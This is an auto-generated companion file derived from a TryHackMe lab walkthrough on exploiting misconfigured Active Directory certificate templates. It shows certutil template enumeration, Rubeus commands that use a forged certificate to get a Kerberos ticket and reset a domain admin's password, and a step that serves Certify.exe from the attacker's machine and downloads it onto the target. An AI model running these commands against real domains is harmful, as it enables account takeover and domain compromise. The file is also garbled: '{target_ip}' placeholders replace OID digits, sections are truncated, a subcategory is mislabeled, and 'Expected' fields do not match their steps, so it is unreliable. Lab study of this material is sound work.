# AD Certificate Templates

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B9355DAE7FC7FC77`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: AD Certificate Templates.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/AD%20Certificate%20Templates.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Walkthrough on the exploitation of misconfigured AD certificate templates

## Concept

Walkthrough on the exploitation of misconfigured AD certificate templates

## Objective

Reproduce the documented solution for AD Certificate Templates and recover the flag.

## Prerequisites

- Install: sudo apt install remmina

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Certificate template enumeration
- Generating a malicious certificate
- User impersonation through a certificate
- Conclusion

## Tools

python, file, openssl

## Phases

### enumeration: Certificate template enumeration

The first step in this path is to enumerate all certificate templates to identify vulnerable ones and understand what is required to exploit them. Luckily, Windows has some awesome built-in tools that can be used to enumerate all certificate templates and their associated policies. The most common approach is to use certutil. If we have access to a domain-joined computer and are authenticated to the domain, we can execute the following command in a cmd window to enumerate all templates and store

**Expected:** login using remmina

┌──(witty㉿kali)-[~/Downloads/CVE-2022-26923]
└─$ remmina                                                        
Command 'remmina' not found, but can be installed with:
sudo apt install remmina
Do you want to install it? (N/y)y

Microsoft Windows [Version 10.0.17763.1098]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\thm>cd Desktop

C:\Users\thm\Desktop>certutil -v -template > cert_templates.txt

Name: Active Directory Enrollment Policy
  Id: {163768E2-712B-4E97-A6A3-5E597F91D6F4}
  Url: ldap:
35 Templates:

  Template[0]:
  TemplatePropCommonName = Administrator
  TemplatePropFriendlyName = Administrator
  TemplatePropEKUs =
4 ObjectIds:
    {target_ip}.{target_ip}.3.1 Microsoft Trust List Signing
    {target_ip}.{target_ip}.3.4 Encrypting File System
    {target_ip}.{target_ip}.4 Secure Email
    {target_ip}.{target_ip}.2 Client Authentication

  TemplatePropCryptoProviders =
    0: Microsoft Enhanced Cryptographic Provider v1.0
    1: Microsoft Base Cryptographic Provide

### analysis: Generating a malicious certificate

Now that we identified a certificate template that we can exploit, it is time to generate the certificate request. You could do this step from the command line if you wanted to, but why make your life difficult when Microsoft just allows you to do hacking through the click of some buttons! To request a new certificate, we will use the Microsoft Management Console. Load up the console by typing _mmc_ in a run window: This will bring up the MMC window. In this window, click File -> Add/Remove Snap

**Expected:** return to the main console screen.

### analysis: User impersonation through a certificate

Now we can finally impersonate a user. To perform this, two steps are required: Use the certificate to request a Kerberos ticket granting ticket (TGT) Load the Kerberos TGT into your hacking platform of choice For the first step, we will be using Rubeus. An already compiled version is available in the C:\THMTools\ directory. Open a command prompt window and navigate to this directory. We will use the following command to request the TGT: Rubeus.exe asktgt /user:svc.gitlab /enctype:aes256 /certif

**Expected:** C:\THMTools> .\Rubeus.exe asktgt /user:svc.gitlab /enctype:aes256 /certificate:vulncert.pfx /password:<REDACTED_SECRET> /outfile:svc.gitlab.kirbi /domain:lunar.eruca.com /dc:{target_ip}
          ______        _
         (_____ \      | |
          _____) )_   _| |__  _____ _   _  ___
         |  __  /| | | |  _ \| ___ | | | |/___)
         | |  \ \| |_| | |_) ) ____| |_| |___ |
         |_|   |_|____/|____/|_____)____/(___/
       
         v2.0.0
       
       [*] Action: Ask TGT
       
       [*] Using PKINIT with etype aes256_cts_hmac_sha1 and subject: CN=vulncert
       [*] Building AS-REQ (w/ PKINIT preauth) for: 'lunar.eruca.com\svc.gitlab'
       [+] TGT request successful!
       [*] base64(ticket.kirbi):
       
             doIGADCCBfygAwIBBaEDAgEWooIE+jCCBPZhggTyMIIE7qADAgEFoREbD0xVTkFSLkVSVUNBLkNPTaIk
             MCKgAwIBAqEbMBkbBmtyYnRndBsPbHVuYXIuZXJ1Y2EuY29to4IErDCCBKigAwIBEqEDAgECooIEmgSC
             BJaqEcIY2IcGQKFNgPbDVY0ZXsEdeJAmAL2ARoESt1XvdKC5Y94GECr+FoxztaW2DVmTpou8
...
C:\THMTools> .\Rubeus.exe changepw /ticket:svc.gitlab.kirbi /new:Tryhackme! /dc:LUNDC.lunar.eruca.com /targetuser:lunar.eruca.com\da-nread
           ______        _
          (_____ \

### analysis: Conclusion

That's a wrap! In this lab, we showed a possible method to exploit misconfigured AD certificate templates. As mentioned previously, there are several different potential toxic parameter combinations that you can look to exploit. Have a read through the SpecterOps whitepaper if you are interested in learning more. Since the lab contains a full Domain Controller and you now have DA access, you can look to configure your own certificate templates to play around with. Have fun! Answer the questions

**Expected:** another way

┌──(witty㉿kali)-[~/Downloads/Ghostpack-CompiledBinaries]
└─$ ls
 Certify.exe                        README.md             SharpDPAPI.exe
'dotnet v3.5 compiled binaries'     RestrictedAdmin.exe   SharpDump.exe
'dotnet v4.5 compiled binaries'     Rubeus.exe            SharpRoast.exe
'dotnet v4.7.2 compiled binaries'   SafetyKatz.exe        SharpUp.exe
 Koh.exe                            Seatbelt.exe          SharpWMI.exe
 LockLess.exe                       SharpChrome.exe
                                                                                   
┌──(witty㉿kali)-[~/Downloads/Ghostpack-CompiledBinaries]
└─$ python3 -m http.server 1337
Serving HTTP on 0.0.0.0 port 1337 (http://0.0.0.0:1337/) ...
{target_ip} - - [16/Feb/2023 17:16:23] "GET /Certify.exe HTTP/1.1" 200 -

C:\THMTools>powershell
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\THMTools> iwr http://{target_ip}:1337/Certify.exe -outfile C:\THMTools\Certify.exe

PS C:\THMT

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `AD Certificate Templates.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/AD%20Certificate%20Templates.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
